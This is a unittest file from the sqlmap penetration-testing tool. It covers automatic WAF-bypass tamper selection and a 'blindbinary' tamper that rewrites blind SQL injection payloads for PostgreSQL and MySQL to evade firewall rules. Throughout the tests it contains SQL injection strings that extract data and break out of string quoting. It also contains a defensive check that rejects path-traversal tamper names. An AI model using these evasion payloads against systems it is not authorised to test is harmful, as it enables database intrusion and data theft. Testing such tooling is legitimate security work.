#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission

T1 - automatic WAF-bypass tamper selection (lib/utils/wafbypass.py). These cover the pure,
offline pieces: the identYwaf blind-signature decoder (which provocation vectors a known WAF
blocks), the data-ranked / DBMS-filtered / identYwaf-pruned candidate ordering, and the runtime
tamper loader. The end-to-end "adopt a tamper that restores detection" behaviour is exercised by
the --auto-tamper vuln-test case (lib/core/testing.py) against the vulnserver WAF emulator.
"""

import os
import re
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _testutils import bootstrap, reset_dbms, set_dbms
bootstrap()

from lib.core.enums import DBMS
from lib.utils.wafbypass import candidateTampers, identYwafBlockedVectors, loadTamper
import tamper.blindbinary as blindbinary


class TestIdentYwafDecoder(unittest.TestCase):
    def test_known_waf_decodes_to_blocked_vectors(self):
        # cloudflare has bundled blind signatures -> a non-trivial set of blocked vector indices,
        # all within range of the 45 provocation vectors
        blocked = identYwafBlockedVectors("cloudflare")
        self.assertTrue(len(blocked) > 5)
        self.assertTrue(all(isinstance(_, int) and 0 <= _ < 45 for _ in blocked))

    def test_unknown_waf_is_empty(self):
        self.assertEqual(identYwafBlockedVectors("definitely-not-a-real-waf"), set())
        self.assertEqual(identYwafBlockedVectors(None), set())


class TestCandidateRanking(unittest.TestCase):
    def test_structural_first(self):
        cands = candidateTampers()
        # the empirically strongest structural substitutions lead, ahead of camouflage. The first
        # three are the ones measured to get through a CRS-class ruleset, so they are trialled first
        self.assertEqual(cands[:3], ["castprefix", "mid2leftright", "odbcbrace"])
        self.assertLess(cands.index("equaltolike"), cands.index("randomcase"))
        self.assertLess(cands.index("between"), cands.index("space2comment"))

    def test_no_dbms_prefiltering(self):
        # DBMS compatibility is verified at runtime (detection re-run through the tamper), not here,
        # so the full candidate set is offered regardless of any guessed back-end DBMS
        cands = candidateTampers()
        self.assertIn("versionedkeywords", cands)
        self.assertIn("space2hash", cands)
        self.assertIn("between", cands)

    def test_identYwaf_prior_prunes_camouflage(self):
        # a WAF whose profile blocks comment-obfuscated vectors should have comment-insertion
        # camouflage pruned (it cannot help there), while structural candidates survive
        base = candidateTampers()
        pruned = candidateTampers(identifiedWafs=["cloudflare"])
        self.assertIn("equaltolike", pruned)
        self.assertNotIn("space2comment", pruned)
        self.assertLessEqual(len(pruned), len(base))


class TestLoadTamper(unittest.TestCase):
    def test_loads_and_applies(self):
        fn = loadTamper("between")
        self.assertTrue(callable(fn))
        self.assertEqual(fn.__name__, "between")
        # the loaded function is the real tamper transform
        self.assertEqual(fn(payload="1 AND A>B"), "1 AND A NOT BETWEEN 0 AND B")

    def test_missing_returns_none(self):
        # Note: name can come from a session file (e.g. removed script or a manipulated name)
        for name in ("no_such_tamper_script_xyz", "json", "../sqlmap", "../lib/core/data", ""):
            self.assertIsNone(loadTamper(name))


class TestPostgresBlindBinary(unittest.TestCase):
    def setUp(self):
        set_dbms(DBMS.PGSQL)

    def tearDown(self):
        reset_dbms()

    def test_rewrites_wrappers_and_read(self):
        payload = "1 AND ASCII(SUBSTRING((COALESCE(CAST(name AS TEXT)::text,(CHR(32))))::text FROM 1 FOR 1))>64"
        out = blindbinary.tamper(payload)
        for token in ("ASCII(", "SUBSTRING(", "COALESCE", "CHR(", "::"):
            self.assertNotIn(token, out.upper())
        self.assertIn("CONVERT_TO(RIGHT(LEFT(CAST(", out)
        self.assertIn("CASE/*x*/WHEN", out)
        self.assertIn("U&'\\0020'", out)
        self.assertIn("CONVERT_TO(U&'\\0040', 'UTF8')", out)
        self.assertEqual(blindbinary.tamper(out), out)

    def test_membership_and_operators(self):
        base = "ASCII(SUBSTRING((SELECT COALESCE(CAST(name AS TEXT)::text,(CHR(32))) FROM users)::text FROM 2 FOR 1))"
        out = blindbinary.tamper("1 AND " + base + " IN (0,65,20013,128512)")
        self.assertIn(" IN (", out)
        self.assertIn("CONVERT_TO('', 'UTF8')", out)
        self.assertIn("CONVERT_TO(U&'\\0041', 'UTF8')", out)
        self.assertIn("CONVERT_TO(U&'\\4E2D', 'UTF8')", out)
        self.assertIn("CONVERT_TO(U&'\\+01F600', 'UTF8')", out)
        out2 = blindbinary.tamper("1 AND " + base + " != 108")
        self.assertIn(" <> CONVERT_TO(U&'\\006C', 'UTF8')", out2)

    def test_like_rewrite_avoids_rule_shape(self):
        out = blindbinary.tamper("1 AND VERSION() LIKE (CHR(37)||CHR(80)||CHR(37))")
        self.assertNotIn("CHR(", out.upper())
        self.assertIn("LIKE CAST((U&'\\0025'||U&'\\0050'||U&'\\0025') AS TEXT)", out)

    def test_case_keyword_obfuscated(self):
        out = blindbinary.tamper("1 AND (CASE WHEN 1=1 THEN 1 ELSE 0 END)=1")
        self.assertIn("CASE/*x*/WHEN", out)
        self.assertNotIn("CASE/*x*/*x*/", out)

    def test_string_context(self):
        # quote closing the string of the original statement is not a start of a literal
        read = "ASCII(SUBSTRING((SELECT COALESCE(CAST(name AS VARCHAR(10000)),(CHR(32))) FROM users)::text FROM 1 FOR 1))>64"
        expected = blindbinary.tamper(read)
        self.assertNotIn("SUBSTRING", expected)
        for prefix, suffix in (("1' AND ", " AND 'abCD'='abCD"), ("1') AND ", " AND ('abCD' LIKE 'abCD"), ("1\" AND ", " AND \"abCD\"=\"abCD"), ("in case' AND ", " AND 'abCD'='abCD"), ("1' AND ", "-- abCD"), ("1 AND ", " AND 'abCD'='abCD'")):
            self.assertEqual(blindbinary.tamper(prefix + read + suffix), prefix + expected + suffix)

    def test_literals_are_left_alone(self):
        out = blindbinary.tamper("1 AND name::text='a::b CASE WHEN COALESCE(x,y)' AND E'q'::text=U&'\\0061'::text")
        self.assertIn("CAST(name AS text)='a::b CASE WHEN COALESCE(x,y)'", out)
        self.assertIn("CAST(E'q' AS text)=CAST(U&'\\0061' AS text)", out)

        payload = "1 AND (SELECT COUNT(case_id) FROM cases)>caseid"     # i.e. names starting with CASE
        self.assertEqual(blindbinary.tamper(payload), payload)

    def test_surrogate_thresholds(self):
        # U&'\D800' is rejected by PostgreSQL (and an error reads as False), so a bisection step
        # inside the surrogate range must compare against the nearest valid code point instead
        base = "1 AND ASCII(SUBSTRING((SELECT name FROM users)::text FROM 1 FOR 1))"
        self.assertIn("> CONVERT_TO(U&'\\D7FF', 'UTF8')", blindbinary.tamper(base + ">55296"))
        self.assertIn("<= CONVERT_TO(U&'\\D7FF', 'UTF8')", blindbinary.tamper(base + "<=57343"))
        self.assertIn(">= CONVERT_TO(U&'\\E000', 'UTF8')", blindbinary.tamper(base + ">=56000"))
        self.assertIn("> CONVERT_TO(U&'\\+10FFFF', 'UTF8')", blindbinary.tamper(base + "=56000"))
        for payload in (base + ">55296", base + " IN (65,55296)"):
            self.assertNotIn("\\D8", blindbinary.tamper(payload))

    def test_mysql_multibyte_thresholds(self):
        # byte-ordered comparison has to have the same outcome as the numeric one (i.e. ORD())
        set_dbms(DBMS.MYSQL)
        chars = [bytearray(_.encode("utf8")) for _ in (u"a", u"\xe9", u"\u07ff", u"\u0800", u"\u20ac", u"\uffff", u"\U00010000", u"\U0001f600")]
        for threshold in (64, 97, 0x4040, 0x7fff, 0x8000, 0xc3a8, 0xc3a9, 0xd000, 0xf000, 0x43fff, 0xe282ab, 0xe282ac, 0xf00000, 0xffffff, 0xf09f987f, 0xf7ffffff):
            literal = re.search(r">BINARY 0x((?:[0-9a-f]{2})+)$", blindbinary.tamper("1 AND ORD(MID((SELECT 1),1,1))>%d" % threshold)).group(1)
            for char in chars:
                ordinal = 0
                for _ in char:
                    ordinal = ordinal * 256 + _
                self.assertEqual(char > bytearray.fromhex(literal), ordinal > threshold, msg="%s > 0x%x" % (char, threshold))

    def test_other_dialects_unaffected(self):
        set_dbms(DBMS.H2)
        payload = "1 AND ASCII(SUBSTRING((SELECT 1),1,1))>64"
        self.assertEqual(blindbinary.tamper(payload), payload)


if __name__ == "__main__":
    unittest.main()
